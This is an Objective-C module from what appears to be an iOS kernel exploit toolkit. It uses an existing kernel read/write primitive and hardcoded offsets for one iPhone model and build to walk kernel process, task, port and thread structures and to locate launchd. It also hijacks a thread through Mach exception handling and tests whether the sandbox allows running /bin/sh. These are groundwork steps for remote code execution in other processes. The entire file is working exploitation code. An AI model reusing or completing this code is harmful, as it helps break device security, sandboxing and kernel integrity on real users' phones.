// Sources/Modules/KPStage3RemoteCallProbeModule.m
#import "KPStage3RemoteCallProbeModule.h"
#import "KPStage3KernelHelpers.h"
#import "KPSoftSymbols.h"

#import <UIKit/UIKit.h>
#import <dlfcn.h>
#import <mach/mach.h>
#import <mach/mach_port.h>
#import <stdlib.h>
#import <string.h>
#import <unistd.h>

#ifndef MPO_PROVISIONAL_ID_PROT_OPTOUT
#define MPO_PROVISIONAL_ID_PROT_OPTOUT 0x8000
#endif

typedef struct {
    uint64_t __x[29];
    uint64_t __fp;
    uint64_t __lr;
    uint64_t __sp;
    uint64_t __pc;
    uint32_t __cpsr;
    uint32_t __flags;
} kp_rc_thread_state64;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t exception;
    uint32_t codeCnt;
    uint64_t codeFirst;
    uint64_t codeSecond;
    uint32_t flavor;
    uint32_t old_stateCnt;
    kp_rc_thread_state64 threadState;
    uint64_t padding[2];
} kp_rc_exc_msg;

typedef struct {
    mach_msg_header_t Head;
    uint64_t NDR;
    uint32_t RetCode;
    uint32_t flavor;
    uint32_t new_stateCnt;
    kp_rc_thread_state64 threadState;
} __attribute__((packed)) kp_rc_exc_reply;

#if defined(__arm64__) || defined(__aarch64__)
__attribute__((naked, noinline))
static void KPS3ReturnTrap(void) {
    __asm__ volatile(
        "mov x9, #0x401\n"
        "ldr x9, [x9]\n"
        "brk #0\n");
}
#else
static void KPS3ReturnTrap(void) {
    volatile uint64_t *bad = (volatile uint64_t *)(uintptr_t)0x401;
    *bad = 0;
}
#endif

static uint64_t KPS3DecodeIPCTable39(uint64_t raw) {
    uint64_t value = raw & UINT64_C(0x7fffffffff);
    if (!(value & UINT64_C(0x4000000000))) {
        if (!value) return 0;
        value = (value & UINT64_C(0x7fffffc000)) | UINT64_C(0x4000000000);
    } else {
        value &= UINT64_C(0x7fffffffe0);
    }
    return KPStripKernelPtr39(value);
}

static BOOL KPS3RunSelfExceptionRoundtrip(NSMutableString *report) {
    mach_port_options_t opts = {
        .flags = MPO_INSERT_SEND_RIGHT | MPO_PROVISIONAL_ID_PROT_OPTOUT,
        .mpl = { .mpl_qlimit = 0 }
    };
    mach_port_t exPort = MACH_PORT_NULL;
    kern_return_t kr = mach_port_construct(mach_task_self(), &opts, 0, &exPort);
    if (kr != KERN_SUCCESS || !exPort) {
        [report appendFormat:@"  self_exc mach_port_construct failed kr=0x%x\n", kr];
        return NO;
    }

    mach_port_t thread = MACH_PORT_NULL;
    void *stack = malloc(0x8000);
    BOOL ok = NO;
    @try {
        if (!stack) return NO;
        memset(stack, 0, 0x8000);
        kr = thread_create(mach_task_self(), &thread);
        if (kr != KERN_SUCCESS || !thread) {
            [report appendFormat:@"  self_exc thread_create failed kr=0x%x\n", kr];
            return NO;
        }
        kr = thread_set_exception_ports(thread,
            EXC_MASK_BAD_ACCESS | EXC_MASK_BAD_INSTRUCTION, exPort,
            EXCEPTION_STATE | MACH_EXCEPTION_CODES, ARM_THREAD_STATE64);
        if (kr != KERN_SUCCESS) {
            [report appendFormat:@"  self_exc thread_set_exception_ports kr=0x%x\n", kr];
            return NO;
        }
        void *getpidPtr = dlsym(RTLD_DEFAULT, "getpid");
        if (!getpidPtr) return NO;
        _Static_assert(sizeof(arm_thread_state64_t) == sizeof(kp_rc_thread_state64),
                       "unexpected ARM_THREAD_STATE64 layout");
        kp_rc_thread_state64 st = {0};
        mach_msg_type_number_t stateCount = ARM_THREAD_STATE64_COUNT;
        kr = thread_get_state(thread, ARM_THREAD_STATE64, (thread_state_t)&st, &stateCount);
        if (kr != KERN_SUCCESS || stateCount != ARM_THREAD_STATE64_COUNT) {
            [report appendFormat:@"  self_exc thread_get_state kr=0x%x count=%u\n", kr, stateCount];
            return NO;
        }
        memset(st.__x, 0, sizeof(st.__x));
        st.__fp = 0;
        st.__sp = (uint64_t)(uintptr_t)stack + 0x4000;
        arm_thread_state64_t signedState = {0};
        memcpy(&signedState, &st, sizeof(st));
        void (*trapFptr)(void) = KPS3ReturnTrap;
        arm_thread_state64_set_pc_fptr(signedState, getpidPtr);
        arm_thread_state64_set_lr_fptr(signedState, trapFptr);
        memcpy(&st, &signedState, sizeof(st));
        kr = thread_set_state(thread, ARM_THREAD_STATE64, (thread_state_t)&st, ARM_THREAD_STATE64_COUNT);
        if (kr != KERN_SUCCESS) {
            [report appendFormat:@"  self_exc thread_set_state kr=0x%x\n", kr];
            return NO;
        }
        kr = thread_resume(thread);
        if (kr != KERN_SUCCESS) {
            [report appendFormat:@"  self_exc thread_resume kr=0x%x\n", kr];
            return NO;
        }
        kp_rc_exc_msg exc = {0};
        kr = mach_msg(&exc.Head, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                      0x160, exPort, 3000, MACH_PORT_NULL);
        if (kr == KERN_SUCCESS) {
            uint64_t ret = exc.threadState.__x[0];
            ok = (exc.exception == EXC_BAD_ACCESS && ret == (uint64_t)getpid());
            [report appendFormat:@"  self_exc mach_msg %@ exc=0x%x code1=0x%llx x0=%llu expected=%d flags=0x%x\n",
             ok ? @"PASS" : @"FAIL", exc.exception,
             (unsigned long long)exc.codeSecond, (unsigned long long)ret,
             getpid(), exc.threadState.__flags];
            thread_suspend(thread);
            uint8_t replyBuf[0x13c] = {0};
            kp_rc_exc_reply *reply = (kp_rc_exc_reply *)replyBuf;
            reply->Head.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_MOVE_SEND_ONCE, 0);
            reply->Head.msgh_size = sizeof(replyBuf);
            reply->Head.msgh_remote_port = exc.Head.msgh_remote_port;
            reply->Head.msgh_id = exc.Head.msgh_id + 100;
            reply->NDR = exc.NDR;
            reply->flavor = ARM_THREAD_STATE64;
            reply->new_stateCnt = ARM_THREAD_STATE64_COUNT;
            memcpy(&reply->threadState, &exc.threadState, sizeof(kp_rc_thread_state64));
            mach_msg((mach_msg_header_t *)replyBuf, MACH_SEND_MSG, sizeof(replyBuf), 0, MACH_PORT_NULL,
                     MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
        } else {
            [report appendFormat:@"  self_exc mach_msg timeout/fail kr=0x%x\n", kr];
        }
    } @finally {
        if (thread != MACH_PORT_NULL) {
            thread_terminate(thread);
            mach_port_deallocate(mach_task_self(), thread);
        }
        mach_port_destruct(mach_task_self(), exPort, 0, 0);
        if (stack) free(stack);
    }
    return ok;
}

@interface KPStage3RemoteCallProbeModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPStage3RemoteCallProbeModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"stage3.branch_b.remotecall_offsets";
        _title = @"RemoteCall Offsets Probe (KRW)";
        _subtitle = @"Branch B2: validate proc/task/itk_space/ipc_space chain on 24A446";
        _icon = @"point.3.connected.trianglepath.dotted";
        _section = KPTestSectionStage3BranchB;
    }
    return self;
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString string];
    [report appendString:@"=== KexProofV6 · Stage 3 Branch B2: RemoteCall Offsets Verification ===\n"];

    NSString *machine = KPS3SysctlString("hw.machine");
    NSString *build = KPS3SysctlString("kern.osversion");
    if (![machine isEqualToString:@"iPhone16,1"] || ![build isEqualToString:@"24A446"]) {
        [report appendString:@"SKIP: Profile table is pinned to iPhone16,1 / 24A446.\nVERDICT: TARGET_MISMATCH\n"];
        return report;
    }
    if (!krw_is_ready()) {
        [report appendString:@"BLOCKED: KRW is not initialized. Tap 'Terminus KRW' first.\nVERDICT: KRW_NOT_READY\n"];
        return report;
    }

    uint64_t slide = krw_info().kernelSlide;
    BOOL bulkActive = KPS3BeginBulkSession(report);
    [report appendFormat:@"Read transport: %@\n",
     bulkActive ? @"bulk_ack_cache (16B)" : @"sealed_read (ANE)"];

    BOOL krwChainOK = NO;
    uint64_t selfProc = 0, inlineTask = 0, procRO = 0, prTask = 0, procUcred = 0;
    uint64_t rawMap = 0, rawItkSpace = 0, rawBsdInfoRO = 0;
    uint32_t selfExcGuard = 0;
    uint64_t itkSpace = 0, bsdInfoRO = 0, rawIsTable = 0, rawIsTask = 0, decodedTable = 0;
    uint64_t taskPortKobj = 0, threadPortKobj = 0, selfThreadTro = 0;
    uint64_t troOwner = 0, troCred = 0, troProc = 0, troTask = 0;
    uint64_t selfThreadCpuData = 0;
    uint32_t selfThreadAst = 0;
    uint64_t launchdProc = 0, launchdTask = 0;
    uint64_t launchdFirstThr = 0, launchdFirstTro = 0, launchdTroTask = 0;
    uint32_t launchdExcGuard = 0;
    NSUInteger walked = 0;
    BOOL sawSelfInAllproc = NO;

    @try {
        selfProc = KPFindSelfProc24A446(slide, report);
        if (!selfProc) {
            [report appendString:@"WARN: self proc not found.\nVERDICT: SELF_PROC_NOT_FOUND\n"];
            return report;
        }

        inlineTask = selfProc + KP24A446ProcTaskOffset;
        uint64_t rawProcRO = 0, rawPrTask = 0, rawProcUcred = 0;
        KPRead64(selfProc + KP24A446ProcROOffset, &rawProcRO);
        procRO = KPStripKernelPtr39(rawProcRO);
        if (KPIsKernelPtr39(procRO)) {
            KPRead64(procRO + KP24A446ProcROTaskOffset, &rawPrTask);
            KPRead64(procRO + KP24A446ProcROUcredOffset, &rawProcUcred);
        }
        prTask = KPStripKernelPtr39(rawPrTask);
        procUcred = KPStripKernelPtr39(rawProcUcred);

        KPRead64(inlineTask + KP24A446TaskMapOffset, &rawMap);
        KPRead64(inlineTask + KP24A446TaskItkSpaceOffset, &rawItkSpace);
        KPRead64(inlineTask + KP24A446TaskBsdInfoROOffset, &rawBsdInfoRO);
        KPRead32(inlineTask + KP24A446TaskExcGuardOffset, &selfExcGuard);

        itkSpace = KPStripKernelPtr39(rawItkSpace);
        bsdInfoRO = KPStripKernelPtr39(rawBsdInfoRO);

        if (KPIsKernelPtr39(itkSpace)) {
            KPRead64(itkSpace + KP24A446IPCSpaceIsTableOffset, &rawIsTable);
            KPRead64(itkSpace + KP24A446IPCSpaceIsTaskOffset, &rawIsTask);
        }
        decodedTable = KPS3DecodeIPCTable39(rawIsTable);

        // Verify self mach_task_self() and mach_thread_self() -> t_tro -> tro_task
        if (KPIsKernelPtr39(decodedTable)) {
            uint64_t taskEntry = decodedTable + ((uint64_t)mach_task_self() >> 8) * KP24A446IPCEntrySize;
            uint64_t rawTaskObj = 0;
            if (KPRead64(taskEntry + KP24A446IPCEntryObjectOffset, &rawTaskObj)) {
                uint64_t obj = KPStripKernelPtr39(rawTaskObj);
                if (KPIsKernelPtr39(obj)) {
                    uint64_t rawKobj = 0;
                    KPRead64(obj + KP24A446IPCPortKobjectOffset, &rawKobj);
                    taskPortKobj = KPStripKernelPtr39(rawKobj);
                }
            }
            mach_port_t thrPort = mach_thread_self();
            uint64_t thrEntry = decodedTable + ((uint64_t)thrPort >> 8) * KP24A446IPCEntrySize;
            uint64_t rawThrObj = 0;
            if (KPRead64(thrEntry + KP24A446IPCEntryObjectOffset, &rawThrObj)) {
                uint64_t obj = KPStripKernelPtr39(rawThrObj);
                if (KPIsKernelPtr39(obj)) {
                    uint64_t rawKobj = 0;
                    KPRead64(obj + KP24A446IPCPortKobjectOffset, &rawKobj);
                    threadPortKobj = KPStripKernelPtr39(rawKobj);
                }
            }
            mach_port_deallocate(mach_task_self(), thrPort);
            if (KPIsKernelPtr39(threadPortKobj)) {
                uint64_t rawTro = 0, rawTroTask = 0, rawCpu = 0;
                KPRead64(threadPortKobj + KP24A446ThreadCpuDataOffset, &rawCpu);
                KPRead64(threadPortKobj + KP24A446ThreadTroOffset, &rawTro);
                KPRead32(threadPortKobj + KP24A446ThreadAstOffset, &selfThreadAst);
                selfThreadCpuData = KPStripKernelPtr39(rawCpu);
                selfThreadTro = KPStripKernelPtr39(rawTro);
                if (KPIsKernelPtr39(selfThreadTro)) {
                    uint64_t rawTroOwner = 0, rawTroCred = 0, rawTroProc = 0;
                    KPRead64(selfThreadTro + KP24A446ThreadTroOwnerOffset, &rawTroOwner);
                    KPRead64(selfThreadTro + KP24A446ThreadTroCredOffset, &rawTroCred);
                    KPRead64(selfThreadTro + KP24A446ThreadTroProcOffset, &rawTroProc);
                    KPRead64(selfThreadTro + KP24A446ThreadTroTaskOffset, &rawTroTask);
                    troOwner = KPStripKernelPtr39(rawTroOwner);
                    troCred = KPStripKernelPtr39(rawTroCred);
                    troProc = KPStripKernelPtr39(rawTroProc);
                    troTask = KPStripKernelPtr39(rawTroTask);
                }
            }
        }

        // Inspect launchd (pid 1) task + thread list head (read-only)
        launchdProc = KPS3FindProcByPid24A446(1, slide, report);
        launchdTask = launchdProc ? (launchdProc + KP24A446ProcTaskOffset) : 0;
        if (launchdTask) {
            uint64_t rawHead = 0;
            KPRead64(launchdTask + KP24A446TaskThreadsOffset, &rawHead);
            KPRead32(launchdTask + KP24A446TaskExcGuardOffset, &launchdExcGuard);
            uint64_t head = KPStripKernelPtr39(rawHead);
            if (KPIsKernelPtr39(head) && head != launchdTask + KP24A446TaskThreadsOffset) {
                launchdFirstThr = head;
                uint64_t rawLTro = 0, rawLTask = 0;
                KPRead64(launchdFirstThr + KP24A446ThreadTroOffset, &rawLTro);
                launchdFirstTro = KPStripKernelPtr39(rawLTro);
                if (KPIsKernelPtr39(launchdFirstTro)) {
                    KPRead64(launchdFirstTro + KP24A446ThreadTroTaskOffset, &rawLTask);
                    launchdTroTask = KPStripKernelPtr39(rawLTask);
                }
            }
        }

        // Bounded allproc walk
        uint64_t curProc = 0;
        KPRead64(KP24A446AllprocUnslid + slide, &curProc);
        NSUInteger maxWalk = (krw_info().sourceGuardSize == 0 || bulkActive) ? 128 : 8;
        while (walked < maxWalk) {
            uint64_t p = KPStripKernelPtr39(curProc);
            if (!KPIsKernelPtr39(p) || (p & 7) != 0) break;
            walked++;
            if (p == selfProc) {
                sawSelfInAllproc = YES;
            }
            uint64_t nextRaw = 0;
            if (!KPRead64(p + KP24A446ProcListNextOffset, &nextRaw) || nextRaw == 0) break;
            curProc = nextRaw;
        }

        krwChainOK = (prTask == inlineTask) && (bsdInfoRO == procRO) &&
                     (KPStripKernelPtr39(rawIsTask) == inlineTask) &&
                     (taskPortKobj == inlineTask) &&
                     (troOwner == threadPortKobj && troProc == selfProc &&
                      troCred == procUcred && troTask == inlineTask) &&
                     (launchdTroTask == launchdTask && launchdTask != 0);
    } @finally {
        KPS3EndBulkSession(bulkActive, report);
    }

    // Run public Mach exception roundtrip after bulk session teardown so kernel cache state is already restored.
    BOOL selfExcOK = KPS3RunSelfExceptionRoundtrip(report);
    void *spawnSym = dlsym(RTLD_DEFAULT, "posix_spawn");
    int sbFork = KPSandboxCheckSoft("process-fork", 0, "");
    int sbExec = KPSandboxCheckSoft("process-exec", 1, "/bin/sh");

    [report appendFormat:@"selfProc       = 0x%016llx\n", (unsigned long long)selfProc];
    [report appendFormat:@"inline task    = 0x%016llx (pr_task match=%@ task_port_match=%@ exc_guard=0x%x)\n",
     (unsigned long long)inlineTask,
     (prTask == inlineTask) ? @"YES" : @"NO",
     (taskPortKobj == inlineTask) ? @"YES" : @"NO",
     selfExcGuard];
    [report appendFormat:@"bsd_info_ro    = 0x%016llx (proc_ro match=%@)\n",
     (unsigned long long)bsdInfoRO, (bsdInfoRO == procRO) ? @"YES" : @"NO"];
    [report appendFormat:@"task.map       = 0x%016llx (raw=0x%016llx)\n",
     (unsigned long long)KPStripKernelPtr39(rawMap), (unsigned long long)rawMap];
    [report appendFormat:@"task.itk_space = 0x%016llx (is_table=0x%016llx decoded=0x%016llx is_task_match=%@)\n",
     (unsigned long long)itkSpace,
     (unsigned long long)KPStripKernelPtr39(rawIsTable),
     (unsigned long long)decodedTable,
     (KPStripKernelPtr39(rawIsTask) == inlineTask) ? @"YES" : @"NO"];
    [report appendFormat:@"self thread    = 0x%016llx t_tro=0x%016llx owner_match=%@ proc_match=%@ cred_match=%@ task_match=%@ cpu_data=0x%016llx ast=0x%x\n",
     (unsigned long long)threadPortKobj, (unsigned long long)selfThreadTro,
     (troOwner == threadPortKobj) ? @"YES" : @"NO",
     (troProc == selfProc) ? @"YES" : @"NO",
     (troCred == procUcred) ? @"YES" : @"NO",
     (troTask == inlineTask) ? @"YES" : @"NO",
     (unsigned long long)selfThreadCpuData, selfThreadAst];
    [report appendFormat:@"launchd(pid=1) = proc=0x%016llx task=0x%016llx exc_guard=0x%x first_thr=0x%016llx tro_task_match=%@\n",
     (unsigned long long)launchdProc, (unsigned long long)launchdTask,
     launchdExcGuard, (unsigned long long)launchdFirstThr,
     (launchdTroTask == launchdTask && launchdTask != 0) ? @"YES" : @"NO"];
    [report appendFormat:@"allproc walk   = %lu procs inspected (saw_self=%@)\n",
     (unsigned long)walked, sawSelfInAllproc ? @"YES" : @"NO"];
    [report appendFormat:@"posix_spawn    = %p | sandbox process-fork=%d process-exec(/bin/sh)=%d\n",
     spawnSym, sbFork, sbExec];

    BOOL ok = krwChainOK && selfExcOK && (spawnSym != NULL);
    [report appendFormat:@"\nVERDICT: %@\n", ok ? @"REMOTECALL_CHAIN_VERIFIED" : @"REMOTECALL_CHAIN_PARTIAL"];
    return report;
}

@end
